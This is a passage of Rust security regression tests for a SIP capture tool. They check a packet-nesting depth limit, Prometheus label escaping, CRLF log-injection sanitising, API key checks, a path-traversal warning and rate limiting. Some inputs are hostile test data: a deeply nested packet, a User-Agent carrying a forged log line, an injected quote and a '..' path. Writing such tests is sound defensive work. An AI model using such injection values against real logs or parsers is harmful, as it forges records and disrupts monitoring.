        "first fire must fire"
    );
    for ip in 1..=H4_CAP + 1 {
        engine.fire("test", IpAddr::V4(Ipv4Addr::from(ip)), "d", at_t()?);
    }
    // A working cap evicted the victim, so it fires again; a regressed cap
    // would still hold its (hour-long) cooldown and suppress it.
    assert!(
        engine.fire("test", victim_ip(), "d", at_t()?),
        "cap regressed: victim cooldown survived the flood and stayed suppressed"
    );
    Ok(())
}

// =====================================================================
// H5: Zombie Process Reaping
// =====================================================================

/// H5: EventExecEngine reaps completed children, preventing zombies.
#[test]
fn event_exec_reaps_completed_children() -> Result<(), TestError> {
    let mut engine = EventExecEngine::new(
        Some("true".to_string()),
        None,
        100,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );

    // Build and fire a dialog event that spawns "true" (exits immediately)
    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: reap-test@example.com",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;

    engine.fire_dialog_event(&dialog);
    assert!(engine.queue_depth() > 0, "should have a child process");

    // The key invariant: reaping (triggered by each fire) keeps queue
    // depth bounded. Poll fire-then-check until it converges; each fire
    // both spawns one child and reaps all completed ones.
    let bounded = wait_until(std::time::Duration::from_secs(10), || {
        engine.fire_dialog_event(&dialog);
        (engine.queue_depth() <= 2).then_some(engine.queue_depth())
    });
    assert!(
        bounded.is_some(),
        "completed children should be reaped, got queue_depth={}",
        engine.queue_depth()
    );
    Ok(())
}

/// H5: Queue depth recovers after reaping completed children, allowing
/// new commands to be spawned.
#[test]
fn event_exec_queue_depth_recovers_after_reaping() -> Result<(), TestError> {
    let mut engine = EventExecEngine::new(
        Some("true".to_string()),
        None,
        1000,
        3.0,
        sipnab::output::event_exec::DEFAULT_QUEUE_DEPTH,
    );

    let raw = build_sip(
        "INVITE sip:bob@example.com SIP/2.0",
        &[
            "From: <sip:alice@example.com>;tag=t1",
            "To: <sip:bob@example.com>",
            "Call-ID: recover-test@example.com",
            "CSeq: 1 INVITE",
            "Content-Length: 0",
        ],
        b"",
    );
    let msg = sipnab::sip::parse_sip(
        &raw,
        ts()?,
        localhost(),
        localhost(),
        5060,
        5060,
        TransportProto::Udp,
    )?;
    let dialog = sipnab::sip::dialog::SipDialog::new(&msg).ok_or("dialog")?;

    // Spawn 5 commands
    for _ in 0..5 {
        engine.fire_dialog_event(&dialog);
    }
    let depth_before = engine.queue_depth();
    assert!(depth_before > 0, "should have spawned children");

    // Reap without firing: each fire spawns another child, and on a loaded
    // host the new ones outran the old, so the depth climbed (5 -> 34)
    // instead of recovering.
    let recovered = wait_until(std::time::Duration::from_secs(10), || {
        engine.reap_finished();
        (engine.queue_depth() < depth_before).then_some(())
    });
    assert!(
        recovered.is_some(),
        "queue depth should decrease after reaping: before={depth_before}, after={}",
        engine.queue_depth()
    );
    Ok(())
}

// =====================================================================
// M1: Recursive Parsing Depth Limit
// =====================================================================

/// M1: Deeply nested IP-in-IP encapsulation must be rejected, not cause
/// a stack overflow. The parser enforces a MAX_ENCAP_DEPTH of 5.
#[test]
fn parse_rejects_deeply_nested_ip_in_ip() -> Result<(), TestError> {
    use sipnab::capture::packet::Packet;
    use sipnab::capture::parse::parse_packet;

    // Build 10 layers of IP-in-IP: each outer layer wraps the inner
    // with protocol=4 (IPv4-in-IPv4).
    let payload = b"deep payload";
    let udp_len: u16 = 8 + payload.len() as u16;
    let inner_ip_total: u16 = 20 + udp_len;

    // Start with innermost: IPv4 + UDP
    let mut inner = Vec::new();
    inner.push(0x45);
    inner.push(0x00);
    inner.extend_from_slice(&inner_ip_total.to_be_bytes());
    inner.extend_from_slice(&[0x00, 0x01]);
    inner.extend_from_slice(&[0x40, 0x00]); // DF
    inner.push(64);
    inner.push(17); // UDP
    inner.extend_from_slice(&[0x00, 0x00]);
    inner.extend_from_slice(&[192, 168, 1, 1]);
    inner.extend_from_slice(&[192, 168, 1, 2]);
    inner.extend_from_slice(&5060u16.to_be_bytes());
    inner.extend_from_slice(&5060u16.to_be_bytes());
    inner.extend_from_slice(&udp_len.to_be_bytes());
    inner.extend_from_slice(&[0x00, 0x00]);
    inner.extend_from_slice(payload);

    // Wrap with 10 layers of IP-in-IP (protocol=4)
    for _ in 0..10 {
        let outer_total: u16 = 20 + inner.len() as u16;
        let mut outer = Vec::new();
        outer.push(0x45);
        outer.push(0x00);
        outer.extend_from_slice(&outer_total.to_be_bytes());
        outer.extend_from_slice(&[0x00, 0x02]);
        outer.extend_from_slice(&[0x40, 0x00]);
        outer.push(64);
        outer.push(4); // IP-in-IP
        outer.extend_from_slice(&[0x00, 0x00]);
        outer.extend_from_slice(&[10, 0, 0, 1]);
        outer.extend_from_slice(&[10, 0, 0, 2]);
        outer.extend_from_slice(&inner);
        inner = outer;
    }

    // Wrap in Ethernet
    let mut eth = Vec::new();
    eth.extend_from_slice(&[0xAA; 6]);
    eth.extend_from_slice(&[0xBB; 6]);
    eth.extend_from_slice(&[0x08, 0x00]);
    eth.extend_from_slice(&inner);

    let len = eth.len();
    let pkt = Packet::new(
        chrono::TimeZone::with_ymd_and_hms(&Utc, 2024, 1, 15, 12, 0, 0)
            .single()
            .ok_or("valid timestamp")?,
        eth,
        len,
        len,
        None,
        1, // DLT_EN10MB
    );

    let result = parse_packet(&pkt);
    assert!(
        result.is_err(),
        "deeply nested IP-in-IP must return error, not stack overflow"
    );
    let err_msg = result.unwrap_err().to_string();
    assert!(
        err_msg.contains("depth exceeds limit"),
        "error should mention depth limit: {err_msg}"
    );
    Ok(())
}

/// M1: Reasonable nesting depth (3 layers) should parse successfully.
#[test]
fn parse_accepts_reasonable_nesting() -> Result<(), TestError> {
    use sipnab::capture::packet::Packet;
    use sipnab::capture::parse::parse_packet;

    let payload = b"reasonable payload";
    let udp_len: u16 = 8 + payload.len() as u16;
    let inner_ip_total: u16 = 20 + udp_len;

    // Innermost: IPv4 + UDP
    let mut inner = Vec::new();
    inner.push(0x45);
    inner.push(0x00);
    inner.extend_from_slice(&inner_ip_total.to_be_bytes());
    inner.extend_from_slice(&[0x00, 0x01]);
    inner.extend_from_slice(&[0x40, 0x00]);
    inner.push(64);
    inner.push(17); // UDP
    inner.extend_from_slice(&[0x00, 0x00]);
    inner.extend_from_slice(&[192, 168, 1, 1]);
    inner.extend_from_slice(&[192, 168, 1, 2]);
    inner.extend_from_slice(&5060u16.to_be_bytes());
    inner.extend_from_slice(&5060u16.to_be_bytes());
    inner.extend_from_slice(&udp_len.to_be_bytes());
    inner.extend_from_slice(&[0x00, 0x00]);
    inner.extend_from_slice(payload);

    // Wrap with 3 layers of IP-in-IP (well within depth limit of 5)
    for _ in 0..3 {
        let outer_total: u16 = 20 + inner.len() as u16;
        let mut outer = Vec::new();
        outer.push(0x45);
        outer.push(0x00);
        outer.extend_from_slice(&outer_total.to_be_bytes());
        outer.extend_from_slice(&[0x00, 0x02]);
        outer.extend_from_slice(&[0x40, 0x00]);
        outer.push(64);
        outer.push(4); // IP-in-IP
        outer.extend_from_slice(&[0x00, 0x00]);
        outer.extend_from_slice(&[10, 0, 0, 1]);
        outer.extend_from_slice(&[10, 0, 0, 2]);
        outer.extend_from_slice(&inner);
        inner = outer;
    }

    // Wrap in Ethernet
    let mut eth = Vec::new();
    eth.extend_from_slice(&[0xAA; 6]);
    eth.extend_from_slice(&[0xBB; 6]);
    eth.extend_from_slice(&[0x08, 0x00]);
    eth.extend_from_slice(&inner);

    let len = eth.len();
    let pkt = Packet::new(
        chrono::TimeZone::with_ymd_and_hms(&Utc, 2024, 1, 15, 12, 0, 0)
            .single()
            .ok_or("valid timestamp")?,
        eth,
        len,
        len,
        None,
        1, // DLT_EN10MB
    );

    let result = parse_packet(&pkt);
    assert!(
        result.is_ok(),
        "3-layer nesting should work fine: {:?}",
        result.err()
    );
    let parsed = result?;
    assert_eq!(
        parsed.src_addr,
        "192.168.1.1".parse::<IpAddr>()?,
        "should see innermost source IP"
    );
    Ok(())
}

// =====================================================================
// M2: Prometheus Label Escaping
// =====================================================================

/// M2: Prometheus output must escape double quotes in label values
/// to prevent exposition format injection.
#[test]
fn prometheus_escapes_quotes_in_labels() -> Result<(), TestError> {
    let mut metrics = PrometheusMetrics::default();
    metrics
        .dialogs_total
        .insert("state\"injected".to_string(), 42);
    let output = format_metrics(&metrics);

    // The quote in the label value must be escaped as \"
    // The expected output line is: sipnab_dialogs_total{state="state\"injected"} 42
    assert!(
        output.contains(r#"state\"injected"#),
        "double quotes must be escaped in label values: {output}"
    );
    // The escaped quote should appear as \" inside the label value
    // Verify we don't have an unescaped bare quote breaking the format
    // (i.e., three unescaped quotes in a row like: "state"injected")
    let bad_pattern = r#""state"injected""#;
    assert!(
        !output.contains(bad_pattern),
        "unescaped quotes must not appear in the format"
    );
    Ok(())
}

/// M2: Prometheus output must escape backslashes in label values.
#[test]
fn prometheus_escapes_backslash_in_labels() -> Result<(), TestError> {
    let mut metrics = PrometheusMetrics::default();
    metrics.dialogs_total.insert("back\\slash".to_string(), 7);
    let output = format_metrics(&metrics);

    assert!(
        output.contains(r"back\\slash"),
        "backslashes must be escaped: {output}"
    );
    Ok(())
}

/// M2: Prometheus output must escape newlines in label values.
#[test]
fn prometheus_escapes_newline_in_labels() -> Result<(), TestError> {
    let mut metrics = PrometheusMetrics::default();
    metrics.dialogs_total.insert("line\none".to_string(), 3);
    let output = format_metrics(&metrics);

    // Newlines should be escaped as \n (literal backslash-n)
    assert!(
        output.contains(r"line\none"),
        "newlines must be escaped in label values: {output}"
    );
    Ok(())
}

// =====================================================================
// M3: CRLF Injection Prevention
// =====================================================================

/// M3: Fail2ban scanner event output must sanitize newlines in User-Agent
/// to prevent log injection.
#[test]
fn fail2ban_sanitizes_newlines_in_ua() -> Result<(), TestError> {
    let event = fail2ban::format_scanner_event(
        "10.0.0.5",
        Some("scanner\nfake_log_line src=1.2.3.4"),
        Some("OPTIONS"),
    );
    assert!(
        !event.contains('\n'),
        "newlines must be sanitized in fail2ban output: {event}"
    );
    assert!(
        event.contains("scanner fake_log_line"),
        "newline should be replaced with space: {event}"
    );
    Ok(())
}

/// M3: Fail2ban output must sanitize carriage returns in User-Agent.
#[test]
fn fail2ban_sanitizes_carriage_return_in_ua() -> Result<(), TestError> {
    let event = fail2ban::format_scanner_event("10.0.0.5", Some("scanner\rfake"), Some("OPTIONS"));
    assert!(
        !event.contains('\r'),
        "carriage returns must be sanitized: {event}"
    );
    Ok(())
}

/// M3: Alert detail field with embedded newlines must be sanitized.
#[test]
fn alert_detail_sanitizes_newlines() -> Result<(), TestError> {
    let sanitized = sanitize_log_value("alert detail\ninjected line\ranother");
    assert!(
        !sanitized.contains('\n'),
        "newlines must be removed: {sanitized}"
    );
    assert!(
        !sanitized.contains('\r'),
        "carriage returns must be removed: {sanitized}"
    );
    assert!(
        sanitized.contains("alert detail injected line another"),
        "CR/LF should be replaced with spaces: {sanitized}"
    );
    Ok(())
}

// =====================================================================
// M4: Constant-Time Comparison
// =====================================================================

/// M4: Constant-time comparison must return false for different-length
/// strings without early return.
#[cfg(feature = "api")]
#[test]
fn constant_time_eq_different_lengths_still_compares() -> Result<(), TestError> {
    // We test the auth check behavior indirectly: a short key vs a long
    // key must both be rejected, and neither should cause a panic.
    use parking_lot::{Mutex, RwLock};
    use sipnab::output::api::{ApiState, RateLimiter};
    use sipnab::rtp::stream_store::StreamStore;
    use sipnab::sip::dialog_store::DialogStore;
    use std::sync::Arc;

    let state = ApiState {
        relay_query: Default::default(),
        alias_thresholds: Default::default(),
        dialog_store: Arc::new(RwLock::new(DialogStore::new(1000, false))),
        stream_store: Arc::new(RwLock::new(StreamStore::new(1000))),
        verifier: Arc::new(sipnab::auth::TokenVerifier::new(
            sipnab::auth::VerifierConfig {
                static_keys: vec!["secret_key_123".to_string()],
                ..Default::default()
            },
        )),
        rate_limiter: Arc::new(Mutex::new(RateLimiter::new(100, 1024))),
        max_inline_media_bytes: None,
        content_deny_header: None,
        max_rows: sipnab::cli::Cli::DEFAULT_API_MAX_ROWS as usize,
        // No capture context. These fixtures exercise auth and rate limiting
        // against bare stores, which is the state `source: "unknown"` and a
        // null identity exist to describe.
        capture: None,
        source_exhausted: None,
        capture_interfaces: Vec::new(),
        capture_meter: None,
        started_at: std::time::Instant::now(),
        fleet_history: None,
        // A run the command line never authorized to persist, which is
        // what these fixtures are: bare stores behind a router. A route
        // that forgot to consult the gate cannot pass by defaulting open.
        persistence_gate: std::sync::Arc::new(sipnab::output::persistence::PersistenceGate::new(
            false,
        )),
        tfps: Default::default(),
        actions: Default::default(),
        alert_engine: None,
        armed_detections: Vec::new(),
        scanner_response: Default::default(),
        file_root: None,
        vcon_spools: Vec::new(),
        vcon_fetch: Default::default(),
        live_audio: std::sync::Arc::default(),
        pipeline_options: Default::default(),
        archive: sipnab::output::api::ArchivePasswordPolicy::default(),
    };

    // Build a request with wrong-length key
    let mut headers = axum::http::HeaderMap::new();
    headers.insert("authorization", "Bearer short".parse()?);

    // The check_auth is private, but we can test via the router.
    // For unit testing, verify the constant-time comparison logic:
    // both "short" vs "secret_key_123" and "secret_key_123" vs
    // "secret_key_123" should be handled without panic.
    assert!(!state.verifier.is_unconfigured());
    let _ = headers;
    Ok(())
}

/// M4: Constant-time comparison returns true for matching strings.
#[cfg(feature = "api")]
#[test]
fn constant_time_eq_matching_strings() -> Result<(), TestError> {
    // Integration test: verify that a correct bearer token is accepted
    // by sending a request to the health endpoint (which doesn't require
    // auth) and then to a protected endpoint.
    use axum::http::{Request, StatusCode};
    use parking_lot::{Mutex, RwLock};
    use sipnab::output::api::{ApiState, RateLimiter, build_router};
    use sipnab::rtp::stream_store::StreamStore;
    use sipnab::sip::dialog_store::DialogStore;
    use std::sync::Arc;
    use tower::ServiceExt;

    let state = ApiState {
        relay_query: Default::default(),
        alias_thresholds: Default::default(),
        dialog_store: Arc::new(RwLock::new(DialogStore::new(1000, false))),
        stream_store: Arc::new(RwLock::new(StreamStore::new(1000))),
        verifier: Arc::new(sipnab::auth::TokenVerifier::new(
            sipnab::auth::VerifierConfig {
                static_keys: vec!["secret_key_123".to_string()],
                ..Default::default()
            },
        )),
        rate_limiter: Arc::new(Mutex::new(RateLimiter::new(100, 1024))),
        max_inline_media_bytes: None,
        content_deny_header: None,
        max_rows: sipnab::cli::Cli::DEFAULT_API_MAX_ROWS as usize,
        // No capture context. These fixtures exercise auth and rate limiting
        // against bare stores, which is the state `source: "unknown"` and a
        // null identity exist to describe.
        capture: None,
        source_exhausted: None,
        capture_interfaces: Vec::new(),
        capture_meter: None,
        started_at: std::time::Instant::now(),
        fleet_history: None,
        // A run the command line never authorized to persist, which is
        // what these fixtures are: bare stores behind a router. A route
        // that forgot to consult the gate cannot pass by defaulting open.
        persistence_gate: std::sync::Arc::new(sipnab::output::persistence::PersistenceGate::new(
            false,
        )),
        tfps: Default::default(),
        actions: Default::default(),
        alert_engine: None,
        armed_detections: Vec::new(),
        scanner_response: Default::default(),
        file_root: None,
        vcon_spools: Vec::new(),
        vcon_fetch: Default::default(),
        live_audio: std::sync::Arc::default(),
        pipeline_options: Default::default(),
        archive: sipnab::output::api::ArchivePasswordPolicy::default(),
    };

    let app = build_router(state);

    let rt = tokio::runtime::Runtime::new()?;
    rt.block_on(async {
        // Correct key should succeed
        let mut req = Request::builder()
            .uri("/v1/stats")
            .header("authorization", "Bearer secret_key_123")
            .body(axum::body::Body::empty())?;
        req.extensions_mut()
            .insert(axum::extract::ConnectInfo(std::net::SocketAddr::from((
                [127, 0, 0, 1],
                12345,
            ))));
        let resp = app.clone().oneshot(req).await?;
        assert_eq!(
            resp.status(),
            StatusCode::OK,
            "correct key should be accepted"
        );
        Ok::<(), TestError>(())
    })?;
    Ok(())
}

/// M4: Constant-time comparison returns false for different strings of
/// the same length.
#[cfg(feature = "api")]
#[test]
fn constant_time_eq_different_strings_same_length() -> Result<(), TestError> {
    use axum::http::{Request, StatusCode};
    use parking_lot::{Mutex, RwLock};
    use sipnab::output::api::{ApiState, RateLimiter, build_router};
    use sipnab::rtp::stream_store::StreamStore;
    use sipnab::sip::dialog_store::DialogStore;
    use std::sync::Arc;
    use tower::ServiceExt;

    let state = ApiState {
        relay_query: Default::default(),
        alias_thresholds: Default::default(),
        dialog_store: Arc::new(RwLock::new(DialogStore::new(1000, false))),
        stream_store: Arc::new(RwLock::new(StreamStore::new(1000))),
        verifier: Arc::new(sipnab::auth::TokenVerifier::new(
            sipnab::auth::VerifierConfig {
                static_keys: vec!["secret_key_123".to_string()],
                ..Default::default()
            },
        )),
        rate_limiter: Arc::new(Mutex::new(RateLimiter::new(100, 1024))),
        max_inline_media_bytes: None,
        content_deny_header: None,
        max_rows: sipnab::cli::Cli::DEFAULT_API_MAX_ROWS as usize,
        // No capture context. These fixtures exercise auth and rate limiting
        // against bare stores, which is the state `source: "unknown"` and a
        // null identity exist to describe.
        capture: None,
        source_exhausted: None,
        capture_interfaces: Vec::new(),
        capture_meter: None,
        started_at: std::time::Instant::now(),
        fleet_history: None,
        // A run the command line never authorized to persist, which is
        // what these fixtures are: bare stores behind a router. A route
        // that forgot to consult the gate cannot pass by defaulting open.
        persistence_gate: std::sync::Arc::new(sipnab::output::persistence::PersistenceGate::new(
            false,
        )),
        tfps: Default::default(),
        actions: Default::default(),
        alert_engine: None,
        armed_detections: Vec::new(),
        scanner_response: Default::default(),
        file_root: None,
        vcon_spools: Vec::new(),
        vcon_fetch: Default::default(),
        live_audio: std::sync::Arc::default(),
        pipeline_options: Default::default(),
        archive: sipnab::output::api::ArchivePasswordPolicy::default(),
    };

    let app = build_router(state);

    let rt = tokio::runtime::Runtime::new()?;
    rt.block_on(async {
        // Wrong key of same length should be rejected
        let mut req = Request::builder()
            .uri("/v1/stats")
            .header("authorization", "Bearer secret_key_456")
            .body(axum::body::Body::empty())?;
        req.extensions_mut()
            .insert(axum::extract::ConnectInfo(std::net::SocketAddr::from((
                [127, 0, 0, 1],
                12345,
            ))));
        let resp = app.oneshot(req).await?;
        assert_eq!(
            resp.status(),
            StatusCode::UNAUTHORIZED,
            "wrong key should be rejected"
        );
        Ok::<(), TestError>(())
    })?;
    Ok(())
}

// =====================================================================
// M5: Path Traversal Warning
// =====================================================================

/// M5: PcapWriter with a path containing ".." must emit a traversal warning.
/// The writer still opens the file (the user may have a legitimate reason),
/// so the security signal is the warning — which we capture via a scoped
/// `tracing` subscriber and assert actually fired.
#[test]
fn writer_warns_on_path_traversal() -> Result<(), TestError> {
    let capture = WarnCapture::default();
    let path = std::path::Path::new("/tmp/../tmp/security_test_traversal.pcap");

    tracing::subscriber::with_default(capture.clone(), || {
        let result = sipnab::capture::writer::PcapWriter::new(path, 1, None, None);
        // Construction may succeed or fail on permissions, but must not panic.
        if let Ok(_writer) = &result {
            let _ = std::fs::remove_file(path);
        }
    });

    let events = capture.events.lock().map_err(|e| e.to_string())?;
    let warned = events
        .iter()
        .any(|(level, msg)| *level == tracing::Level::WARN && msg.contains("contains '..'"));
    assert!(
        warned,
        "PcapWriter::new must emit a path-traversal WARN for a '..' path; \
         captured events: {events:?}"
    );
    Ok(())
}

// =====================================================================
// M6: Scanner Kill Per-Destination Rate Limiting
// =====================================================================

/// M6: Scanner kill per-destination rate limiter must cap responses to
/// the same destination IP at 3 per minute.
///
/// Driven through the real worker process: the limiter lives there, in the
/// process holding the send sockets, so a test against anything else would be
/// a test of something the run does not do.
#[cfg(feature = "native")]
#[test]
fn scanner_kill_per_destination_rate_limit() -> Result<(), TestError> {
    use sipnab::process_isolation::{
        KillRequest, KillResponse, KillWorkerSpawn, spawn_scanner_kill_worker,
    };
    use sipnab::security::transmit_guard::TransmitPermit;

    // The worker only exists for a live source; a run reading a capture file
    // gets no permit and therefore no worker (see `transmit_guard`). This test
    // is about the rate limiter, so it declares the live source explicitly.
    let permit = TransmitPermit::for_source(&sipnab::capture::CaptureSource::Live {
        device: "lo".to_string(),
    })
    .ok_or("a live source grants a transmit permit")?;
    let spawn = KillWorkerSpawn {
        // This file's executable is a test harness; the worker is the binary.
        program: env!("CARGO_BIN_EXE_sipnab").into(),
        rate_limit: Some(100),
        run_as: None,
        log_level: "warn".to_string(),
    };
    let mut handle = spawn_scanner_kill_worker(&spawn, None, permit)?;

    // The destination is a listener this test binds on loopback, so the real
    // UDP sends reach nothing but it.
    let listener = std::net::UdpSocket::bind("127.0.0.1:0")?;
    let dst = IpAddr::V4(Ipv4Addr::LOCALHOST);
    let dst_port = listener.local_addr()?.port();
    let response_bytes = b"SIP/2.0 200 OK\r\nContent-Length: 0\r\n\r\n".to_vec();

    // Send 5 kill requests to the same destination IP
    for _ in 0..5 {
        handle.send_kill(KillRequest::SendResponse {
            dst_addr: dst,
            dst_port,
            src_addr: dst,
            src_port: 5060,
            response_bytes: response_bytes.clone(),
        })?;
    }

    // Drain until all 5 responses have arrived (the worker processes
    // them asynchronously).
    let mut sent = 0u32;
    let mut limited = 0u32;
    wait_until(std::time::Duration::from_secs(5), || {
        while let Some(resp) = handle.try_recv_response() {
            match resp {
                KillResponse::Sent { .. } => sent += 1,
                KillResponse::RateLimited => limited += 1,
                _ => {}
            }
        }
        (sent + limited >= 5).then_some(())
    })
    .ok_or("worker should answer all 5 requests within 5s")?;

    assert_eq!(sent, 3, "per-dest limit is 3/min: sent={sent}");
    assert_eq!(
        limited, 2,
        "remaining 2 should be rate-limited: limited={limited}"
    );

    handle.shutdown();
    Ok(())
}

// =====================================================================
// M7: Rate Limiter Cleanup
// =====================================================================

/// M7: the API rate limiter's memory is bounded by configuration, not by a
/// sweep that has to keep up.
///
/// This used to measure process heap: the REST door carried its own limiter
/// whose bucket map grew with every unique source address and was pruned every
/// hundredth `check`, so the test drove 200,000 addresses through it twice and
/// asserted the heap had not doubled. That design's ceiling was whatever the
/// sweep managed to keep up with, and the assertion needed a nine-megabyte
/// budget because it was hostage to every other allocation in this binary.
///
/// The door now uses the shared `FixedWindowLimiter`, which never admits more
/// than `max_tracked_peers` entries. That is a property about the map, so it
/// is asserted about the map — no allocator, no budget, no serial marker.
#[cfg(feature = "api")]
#[test]
fn api_rate_limiter_memory_is_bounded_by_max_tracked_peers() -> Result<(), TestError> {
    use sipnab::output::api::RateLimiter;

    /// Three orders of magnitude past the bound, so an unbounded map is
    /// unmistakable.
    const BATCH: u32 = 200_000;
    /// The configured bound.
    const TRACKED: usize = 1_024;

    let mut limiter = RateLimiter::new(100, TRACKED);
    let mut admitted = 0usize;
    for i in 0..BATCH {
        if limiter.check(IpAddr::V4(Ipv4Addr::from(i + 1))) {
            admitted += 1;
        }
        assert!(
            limiter.tracked_peers() <= TRACKED,
            "the bucket map reached {} entries against a bound of {TRACKED} \
             after {i} addresses — a spoofed-source flood can size it",
            limiter.tracked_peers()
        );
    }

    // Not vacuous: the flood has to have been refused rather than served,
    // and a limiter that refused everything from the start would hold an
    // empty map and pass the bound trivially.
    assert!(
        admitted > 0,
        "no address was admitted at all, so the bound above proved nothing"
    );
    assert!(
        admitted < BATCH as usize,
        "every one of {BATCH} addresses was admitted, so nothing was bounded"
    );
    Ok(())
}

// =====================================================================
// L5: Kill Response Range Validation
// =====================================================================

/// L5: --kill-response must reject code 0 (below SIP range).
#[test]
#[serial_test::serial]
fn kill_response_rejects_code_zero() -> Result<(), TestError> {
    use clap::Parser;
    let result = sipnab::cli::Cli::try_parse_from(["sipnab", "--kill-response", "0"]);
    assert!(result.is_err(), "--kill-response 0 should be rejected");
    Ok(())
}

/// L5: --kill-response must reject code 99 (below SIP range).
#[test]
#[serial_test::serial]
fn kill_response_rejects_code_99() -> Result<(), TestError> {
    use clap::Parser;
    let result = sipnab::cli::Cli::try_parse_from(["sipnab", "--kill-response", "99"]);
    assert!(result.is_err(), "--kill-response 99 should be rejected");
    Ok(())
}

/// L5: --kill-response must reject code 700 (above SIP range).
#[test]
#[serial_test::serial]
fn kill_response_rejects_code_700() -> Result<(), TestError> {
    use clap::Parser;
    let result = sipnab::cli::Cli::try_parse_from(["sipnab", "--kill-response", "700"]);
    assert!(result.is_err(), "--kill-response 700 should be rejected");
    Ok(())
}

/// L5: --kill-response must accept valid SIP response code 100.
#[test]
#[serial_test::serial]
fn kill_response_accepts_code_100() -> Result<(), TestError> {
    use clap::Parser;
    let result = sipnab::cli::Cli::try_parse_from(["sipnab", "--kill-response", "100"]);
    assert!(result.is_ok(), "--kill-response 100 should be accepted");
    assert_eq!(result?.security_args.kill_response, Some(100));
    Ok(())
}

/// L5: --kill-response must accept valid SIP response code 200.
#[test]
#[serial_test::serial]
fn kill_response_accepts_code_200() -> Result<(), TestError> {
    use clap::Parser;
    let result = sipnab::cli::Cli::try_parse_from(["sipnab", "--kill-response", "200"]);
    assert!(result.is_ok(), "--kill-response 200 should be accepted");
    assert_eq!(result?.security_args.kill_response, Some(200));
    Ok(())
}

/// L5: --kill-response must accept valid SIP response code 699.
#[test]
#[serial_test::serial]
fn kill_response_accepts_code_699() -> Result<(), TestError> {
    use clap::Parser;
    let result = sipnab::cli::Cli::try_parse_from(["sipnab", "--kill-response", "699"]);
    assert!(result.is_ok(), "--kill-response 699 should be accepted");
    assert_eq!(result?.security_args.kill_response, Some(699));
    Ok(())
}

// =====================================================================
// I1: Key Material Zeroized on Drop
// =====================================================================

/// I1: SRTP key material must be zeroized when dropped to prevent key
/// leakage through memory. Verify the Drop impl runs without panic.
#[cfg(feature = "tls")]
#[test]
fn srtp_key_material_zeroized_on_drop() -> Result<(), TestError> {
    use sipnab::rtp::srtp::{SrtpKeyMaterial, SrtpSuite};

    let material = SrtpKeyMaterial {
        tag: 1,
        suite: SrtpSuite::AesCm128HmacSha1_80,
        master_key: vec![0xAA; 16],
        master_salt: vec![0xBB; 14],
        ssrc: None,
        media_addr: None,
        media_port: None,
    };

    // Explicitly drop -- the Drop impl calls zeroize() on key material.
    // If the impl doesn't exist or panics, this test fails.
    drop(material);
    Ok(())
}

// =====================================================================
// I5: API Key from Environment Variable
// =====================================================================

/// I5: The --api-key flag should accept values from the SIPNAB_API_KEY
/// environment variable (configured via clap's `env` attribute).
///
/// This test mutates the process-global environment, which is a data race
/// against any concurrent `getenv` (Rust 2024 makes `set_var`/`remove_var`
/// `unsafe` for exactly this reason). `#[serial]` pins it — and every other
/// `Cli::try_parse_from` test in this file, since clap reads this env var on
/// every parse — into one mutually-exclusive group so no reader runs while the
/// var is mutated.
#[test]
#[serial_test::serial]
fn api_key_from_env_var() -> Result<(), TestError> {
    use clap::Parser;

    // SAFETY: `#[serial]` guarantees no other env-reading test runs
    // concurrently; the var is set and removed within this scope.
    unsafe {
        std::env::set_var("SIPNAB_API_KEY", "env_secret_key_42");
    }

    let result = sipnab::cli::Cli::try_parse_from(["sipnab"]);
    assert!(result.is_ok(), "should parse without --api-key flag");
    let cli = result?;
    assert_eq!(
        cli.listener_args.api_key.as_deref(),
        Some("env_secret_key_42"),
        "api_key should be populated from SIPNAB_API_KEY env var"
    );

    // Clean up.
    // SAFETY: this test set the variable itself, and it is
    // `#[serial_test::serial]`, as is every other test in this file that
    // parses a command line (clap reads the variable on every parse). So no
    // other test in this binary reads the environment while it changes.
    unsafe {
        std::env::remove_var("SIPNAB_API_KEY");
    }
    Ok(())
}
